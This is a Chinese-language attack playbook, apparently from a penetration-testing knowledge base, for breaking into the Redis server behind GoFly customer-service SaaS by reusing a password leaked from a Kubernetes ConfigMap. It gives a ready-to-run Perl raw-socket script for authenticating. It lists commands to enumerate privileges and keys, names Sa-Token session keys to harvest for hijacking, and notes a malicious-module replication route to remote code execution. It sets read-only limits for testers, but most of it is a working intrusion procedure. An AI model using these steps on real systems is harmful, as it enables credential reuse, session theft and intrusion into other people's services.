# GoFly 客服支撑机 Redis 7.4.2：ConfigMap 口令复用 → 键空间与后台会话只读

适用：GoFly / ansiox 系多租户客服 SaaS 的支撑机（gofly-support-server），Redis 7.x 容器化部署。
与本条同族的两条参考：kb#39567（通用「泄露口令 → 键空间/会话收割」最小 RESP 脚本，可直接拿来跑）、kb#39712（同族 **无鉴权** Redis 收 satoken 坐席票据，机制不同）。

## 前置条件
1. 已有一个能出站到 `<REDIS_HOST>:6379` 的内网执行点（APISIX/网关 Pod 命令执行、SSRF 的 TCP 打点、内网跳板）。
2. 一个候选口令，优先来源：
   - Kubernetes `default` 命名空间 ConfigMap 中的 `requirepass` / `redis.password` 字段；
   - 应用 `application-*.yml`、bootstrap.yml、`.env`、进程环境。
3. Pod 内通常没有 `redis-cli` / `nc`：用 perl 的 `IO::Socket::INET` 或 bash `/dev/tcp` 发裸 RESP。
   Redis 支持 **inline 命令**（直接 `CMD args\r\n`），无空格的口令不必手搓 `*N\r\n$len...` 批量编码。

## Step 1 — 三发定性（先证明通道 + 认证面）
```bash
perl -MIO::Socket::INET -e '
 $s=IO::Socket::INET->new(PeerAddr=>"<REDIS_HOST>",PeerPort=>6379,Timeout=>5) or die "conn:$!";
 for $c ("PING","AUTH <PASSWORD>","DBSIZE"){ print $s "$c\r\n"; print ">> $c => ", scalar(<$s>); }
'
```
期望回显：
```
>> PING => -NOAUTH Authentication required.
>> AUTH <PASSWORD> => +OK
>> DBSIZE => :144
```
判定：`-NOAUTH`（服务真实且开认证）+ `+OK`（口令有效）+ `:N`（N>0 有数据面）→ 凭据复用成立。
任何一步是 HTTP 响应头 / 空回显 → 打到了反代、蜜罐或被代理劫持，结论作废。

## Step 2 — 权限与可升级面（只读）
```
ACL WHOAMI
ACL LIST
INFO server
INFO replication
CONFIG GET dir
CONFIG GET dbfilename
CONFIG GET appendonly
CONFIG GET protected-mode
MODULE LIST
```
典型结果（本类目标）：
- `ACL WHOAMI` → `default`
- `ACL LIST` → `user default on sanitize-payload #<hash> ~* &* +@all`（全命令、全键、全频道）
- `INFO server` → `redis_version:7.4.2`、`executable:/data/redis-server`、`process_id:1`（容器内）
- `CONFIG GET` → `dir=/data`、`dbfilename=export.rdb`、`appendonly=yes`、`protected-mode=no`
- `MODULE LIST` → 空；`INFO replication` → `role:master`

含意（仅登记潜在面，未实测不代表可用）：全权限 + `MODULE LOAD`/`REPLICAOF` 可用 → 存在主从复制投递恶意模块的 RCE 路线，但需要与目标版本（如 7.4.2）兼容的预编译 `exp.so` 以及回连验证；`dir=/data` 落在可写容器卷，需注意不要落盘。

## Step 3 — 键面枚举（严禁 KEYS *）
```
SCAN 0 COUNT 200        # 循环到 cursor=0
TYPE <key>
PTTL <key>
```
按 `<前缀>:` 聚合。GoFly 系典型前缀与语义：

| 前缀 | 数量级（示例） | 语义 / 价值 |
|---|---|---|
| `satoken:login:token:<uuid>` | 4 | Sa-Token 登录票据，string 值通常是 loginId（如 103 / 375） |
| `satoken:login:session:<loginId>` | 同上 | 明文会话对象：loginId、device=pc、TTL（后台在线会话） |
| `sys_config:<n>:team_*` | 84 | 团队配置缓存：登录安全、对话规则、访客队列、第三方应用、WS 配置 |
| `casbin:policy` | 1（大 value） | 后台 RBAC 策略（千条级） |
| `asynq:{default}` 等 | 48 | 异步任务队列统计/载荷 |
| `gofly:sensitivewords*` | 5 | 敏感词表 |
| `ASSIGN` | 2 | 坐席分配状态 |

取证只做 `TYPE`/`PTTL`，需要证明数据面时最多 `GET` 一两个键并截断；不要批量导出明文会话与配置。

## 判据（可写进报告的最小集合）
1. 未认证 `PING` → `-NOAUTH`（阳性对照）；
2. `AUTH <候选口令>` → `+OK`（凭据有效，且口令来自另一处泄漏源 = 凭据复用）；
3. `DBSIZE` / `SCAN` 显示非空键空间，且前缀与业务（satoken / sys_config / casbin / asynq）吻合；
4. `ACL LIST` 显示 `default` 为 `+@all ~* &*` → 权限边界越界。

> 拿到 `satoken:login:*` ≠ 已完成会话劫持：要额外验证该票据能通过目标后台鉴权（构造 `satoken` Cookie / 相应 Header 回放一次只读接口）。本轮未做，勿在报告里写成已接管。

## 失败时的常见原因
- `-WRONGPASS` / `-ERR invalid password`：口令已轮换，或该口令属于别的实例（ConfigMap 多环境混放）。
- 连接超时/拒绝：`protected-mode yes` 且只绑 `127.0.0.1`；或安全组只放行同 namespace。
- `-NOPERM` 或 `ACL WHOAMI` 不是 `default`：目标启用了 ACL 子账号，需 `AUTH <user> <pass>`。
- 回显为 `HTTP/1.1 ...`：端口被反代/蜜罐占用，或执行机走了系统代理。
- `SCAN` 卡住：用了 `KEYS *` 或 `COUNT` 过大，务必分批。

## 边界
只读：`PING/AUTH/ACL/INFO/CONFIG GET/DBSIZE/SCAN/TYPE/PTTL/GET(极少量)`。
不做：`SET/DEL/FLUSHALL/FLUSHDB/CONFIG SET/REPLICAOF/MODULE LOAD`，不导出全量会话，不拿票据去调业务写接口。